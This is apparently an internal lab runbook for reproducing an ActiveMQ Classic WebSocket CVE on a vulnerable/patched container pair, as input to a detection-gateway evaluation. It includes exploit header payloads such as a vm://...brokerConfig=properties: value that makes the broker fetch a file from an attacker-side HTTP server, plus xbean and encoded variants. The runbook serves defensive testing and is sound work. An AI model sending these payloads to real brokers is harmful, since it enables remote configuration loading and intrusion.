# Runbook: Apache ActiveMQ Classic victims

Used by: CVE-2026-149118 (WebSocket subprotocol transport-factory resolution, GHSA-f4mg-cf9c-993j).
Lane: `lab/activemq-149118/`. This file records what the generic pipeline skill cannot carry per
application: which image tags exist, which config the advisory assumes and the image does not ship,
what the answer matrix actually looks like on each side of the fix, and the walls.

## versions

| what | value | how known |
|---|---|---|
| vulnerable range | 5.14.0 <= v < 5.19.13, 6.0.0 <= v < 6.4.1 | advisory GHSA-f4mg-cf9c-993j (CVSS 3.1 8.1) |
| images on Docker Hub | `apache/activemq`: 5.19.5, 5.19.12, 5.19.13, 6.4.0, **6.4.1** (31 tags) | registry API (`auth.docker.io` token + `registry-1.docker.io` blobs) |
| also queried | `apache/activemq-classic` stops at 5.19.2 / 6.2.0; `rmohr/activemq` at 5.15.9 | same |
| `docker manifest inspect` | returns **no inline config** for these OCI manifests - read the config blob instead | measured 2026-12-30 |
| pair used | `docker.io/apache/activemq:6.4.0` (vuln) / `:6.4.1` (patched) | adjacent releases differ only by the fix; 5.19.5 would give xbean RCE but its twin is 8 releases away, and xbean was whitelisted from 5.19.6/6.2.5 onwards |
| image layout | `ACTIVEMQ_HOME=/opt/apache-activemq`, `ACTIVEMQ_CONF=/opt/apache-activemq/conf`, entrypoint `/usr/local/bin/entrypoint.sh activemq console`, exposes 1099, 1883, 5672, 61613, 61614, 61616, 8161 | image config blob |
| Jetty | 6.4.x images run **Jetty 12 (ee11)**; 5.19.x run Jetty 9 - this changes the observable answer, see walls | measured: the 6.4.0 error page is a Jetty 12 `WebSocketException` |

## build (the command that worked)

`lab/activemq-149118/provision.sh` (SSH `operator@10.20.0.226` with `~/.ssh/fleet_dispatch_key`,
`sudo -n podman` on ff-apache02, every command's output and exit status appended to
`lab/activemq-149118/provision.log`):

```bash
lab/activemq-149118/provision.sh                      # both arms
lab/activemq-149118/provision.sh --vuln-only         # one arm
```

It does four things worth naming:

1. `podman pull` both tags (backgrounded with `nohup` over ssh the first time; ~2 min each, log
   `/tmp/ff-amq-pull.log` on the host).
2. Stages `conf/` and `payloads/` to `/tmp/ff-149118-stage` through a **tar-over-ssh** pipe
   (`ssh` on the right of the pipe must NOT carry `-n`; every other ssh call MUST).
3. Runs `ff-activemq-149118-vuln` (host **8196** -> container **61614**) and
   `ff-activemq-149118-patched` (host **8197** -> 61614), each **single-file bind-mounting** the lane's
   `activemq.xml` over `/opt/apache-activemq/conf/activemq.xml:ro`.
4. Publishes **only** 61614 - not 8161 (web console) and not 61616 (openwire) - so the victim surface is
   exactly the connector the CVE is in.

Port choice: ff-apache02 had 8080-8193, 8199, 8443, 8444, 8765, 9000 in use (8194/8195 were the
CVE-2026-161211 pair); 8196/8197 were the next free, and both are now recorded in `lab/manifest.json`.

## preconditions the advisory assumes and a stock container does not ship

* **The `ws` transport connector must be uncommented.** The advisory says WebSocket is disabled by
  default, and the image's own `/opt/apache-activemq/conf/activemq.xml` agrees: the connector is
  commented out even though the image *exposes* 61614. A stock container therefore answers nothing on the
  vulnerable surface - the victim looks dead and is only unconfigured. Fix: mount a conf with

  ```xml
  <transportConnector name="ws" uri="ws://0.0.0.0:61614?maximumConnections=1000&amp;wireFormat.maxFrameSize=10485760"/>
  ```

  uncommented. Take the conf from the image itself (one file per arm) and change only that line plus
  `brokerName`; keep the two files byte-identical apart from `brokerName` so the differential is the
  build's doing.
* **The attacker-side payload server.** The exploit's effect is a *fetch*, so the lane needs an HTTP
  server the broker can reach, serving the `broker.properties` / `broker.xml` the header names. Ours ran
  on the workstation (`10.20.1.148:8098`, `python3 -m http.server` rooted at `/tmp/ff-149118-http`,
  pid in `pid`, access log `access.log`) - confirm reachability from the victim host before believing an
  exploit failure (`curl` from the ff-apache02 shell and from inside another container both answered 200).
  The earlier server on port 8099 had died silently (`BrokenPipeError` in its log, no process), so the
  port moved; **check the listener is alive before each run**, otherwise the run records "no callback" for
  a dead attacker box.
* **Per-run unique payloads.** One `broker.properties` per (arm, run): `ff-149118-<arm>-<stamp>.properties`
  with `brokerName=ff-149118-<arm>-<stamp>`, and the probe asks for *that* file. Without this a callback
  log line cannot be attributed to a request, and the broker reuses a nested broker that already holds
  `tcp://127.0.0.1:61782`, so the second run's nested broker dies with a port-taken error that reads as an
  exploit failure.
* **Gateway fronting (for the A/B).** The gateway strips `Upgrade` and `Connection` as hop-by-hop
  headers and its hyper client does not proxy a `101`, so a proxied upgrade is answered by the broker as a
  plain GET. Front the ws port anyway - the claim is on the header value, and the direct run is the
  exploitability evidence - but record the proxied rows as uncomparable where they genuinely are.

## the answer matrix (measured on the 6.4.0/6.4.1 pair, one raw request per shape)

| shape (all `GET /`, raw socket) | 6.4.0 vuln | 6.4.1 patched |
|---|---|---|
| plain GET, no `Upgrade` header | `200`, 0 bytes (`e3b0c442…`) | `200`, 0 bytes |
| `Sec-WebSocket-Protocol: v12.stomp` | `101 Switching Protocols`, empty body | `101` (echoes the subprotocol) |
| `Sec-WebSocket-Protocol: mqtt` | `101` | `101` |
| `Sec-WebSocket-Protocol: AMQP` | `500`, 706-byte Jetty page (`40c1ebb4…`) | `400`, 418-byte page (`7f1c453e…`) |
| `x-check-<8 hex>` (reference `--check` probe) | `500`, same page | `400`, same page |
| `vm://x?brokerConfig=properties:<attacker>/x.properties#` | `500` **and the broker fetches the file** | `400`, no fetch |
| `vm://x?brokerConfig=xbean:<attacker>/broker.xml#` | `500`, no fetch (xbean protocol whitelisted away) | `400` |
| `vm%3A%2F%2Fx%bf%3FbrokerConfig%3Dxbean%3A…#` | `500` | `400` |

Read the `500` on the vulnerable arm as "the transport factory was consulted and the upgrade then failed";
read the `400` on the fixed arm as "refused before consulting anything". The `101` rows are the benign
control set: the fix does not break STOMP/MQTT clients. The whitelist is **case-sensitive** (`AMQP` gets
the differential instead of a `101` on 6.4.x; the uppercase `V12.STOMP` this sentence also named was never
probed - the table above carries only the lowercase `v12.stomp` row, and the claim moved to the
manifest's `next`, PR #217 review finding F3).

## Verification: the commands, in order

```bash
# 1. victim pair up
lab/activemq-149118/provision.sh --vuln-only     # or with no flag for both arms
# 2. exploit + full answer matrix, published as a poc-run
.venv/bin/python lab/activemq-149118/poc.py --arm both --mode both --stamp <UTCstamp> --publish --json
#    -> data/lab/poc-runs/CVE-2026-149118-<stamp>/{arms.json,check-*,exploit-*,victim-matrix-*,run-command.txt}
# 3. gateway A/B (its own listener per arm, cwd must be the arm dir - see walls)
.venv/bin/python lab/activemq-149118/gw-ab.py --out data/lab/poc-runs/CVE-2026-149118-<stamp> \
    --backend http://10.20.0.226:8196 --port-with 8816 --port-without 8817 \
    --gateway <repository>/dist/fleet-filter-gateway
# 4. session against the deployed listener
.venv/bin/python bin/lab-session.py --name CVE-2026-149118 \
    --probes lab/activemq-149118/session-probes.json --url http://127.0.0.1:8806 \
    --policy var/deploy/policy.toml --gateway <repository>/dist/fleet-filter-gateway \
    --no-victim-log --drain
# 5. gates
.venv/bin/python bin/exploit-regress.py && .venv/bin/python bin/exploit-upstream.py CVE-2026-149118
```

`poc.py` needs no arguments to be correct about attribution (it writes the per-run payload itself);
`--json` is what writes `victim-matrix-<arm>.json`, the file `gw-ab.py` and the store's `verify` blocks
read the expected answers from.

## walls and gotchas

1. **The reference PoC's discriminator does not reproduce on 6.4.x.** `exploit.py --check` scores only
   `101` (vulnerable) and `400` (fixed) and reports **inconclusive/unknown** against the Jetty 12 images,
   which answer `500 ... not upgraded: selected a protocol not present in offered protocols` on the
   vulnerable arm. Do not spend a session trying to make the pair answer `101`; judge the pair by
   500-vs-400 plus the broker log, and record that the 5.19.x (Jetty 9) behaviour differs.
2. **A `200` with an empty body is not evidence of an exploit.** Any request without `Upgrade: websocket`
   gets exactly that on both arms regardless of the `Sec-WebSocket-Protocol` value. The control this lane
   actually recorded is `control-no-upgrade`: a plain `GET /` with no `Upgrade` **and no
   `Sec-WebSocket-Protocol` header**, because `poc.py:206-217` attaches that header only to
   upgrade-shaped shapes. So the run proves the plain-GET baseline; the header-only control this bullet
   used to claim (same headers, no `Upgrade`) was never probed and is now recorded as a gap in the
   manifest's `next` (PR #217 review, finding F3).
3. **`docker manifest inspect` gives no config** for these OCI manifests; pull the config blob from the
   registry API instead (token from `auth.docker.io`, then `registry-1.docker.io/v2/apache/activemq/blobs/<digest>`).
4. **The image exposes ports the config does not listen on.** 61614 is published by the image but
   commented out in `activemq.xml`; a container that "exposes 61614" and answers nothing is the normal
   state, not a broken pull.
5. **podman source-address masquerading.** Requests from the ff-apache02 host shell appear in container
   logs as `10.88.0.1` (the podman bridge gateway); requests from the workstation 10.20.1.148 appear
   with their true address. Read broker-log transport lines with that mapping or you will mis-attribute a
   probe to the wrong attacker.
6. **A transient `systemd-run` gateway unit runs with `cwd=/` unless you pass `-p WorkingDirectory=$PWD`**,
   so the relative `var/deploy/...` spool and map paths resolve against `/`: every detection fails with
   `spool write failed ... Permission denied` while the gateway still serves and
   `bin/gateway-reload.sh` still confirms the reload (friction-255; the earlier report on this lane,
   friction-254, blamed the renderer for not creating the spool dir and was wrong).
7. **The reference PoC is unlicensed**, so nothing from it is vendored; `reference_code` cites the repo
   URL and the lane ships its own `poc.py`.
8. **A per-run payload template must not reuse a nested-broker port.** `transportConnectorURIs=tcp://127.0.0.1:<port>`
   in a second payload collides with the nested broker the first run started; the broker logs a start
   failure that looks like the exploit failing when it is the *second* broker failing to bind.
9. **8161 vs 61614.** The 8161 Jetty web console is a different server from the ws transport connector;
   probing 8161 tells you nothing about this CVE, and the lane deliberately does not publish it.
10. **Do not leave the stack up.** Stop the containers (`sudo -n podman stop ff-activemq-149118-{vuln,patched}`)
    and stop the lane gateway with `bin/gateway-stop.sh --port <port>` - `pkill` is refused by the harness
    on this host.
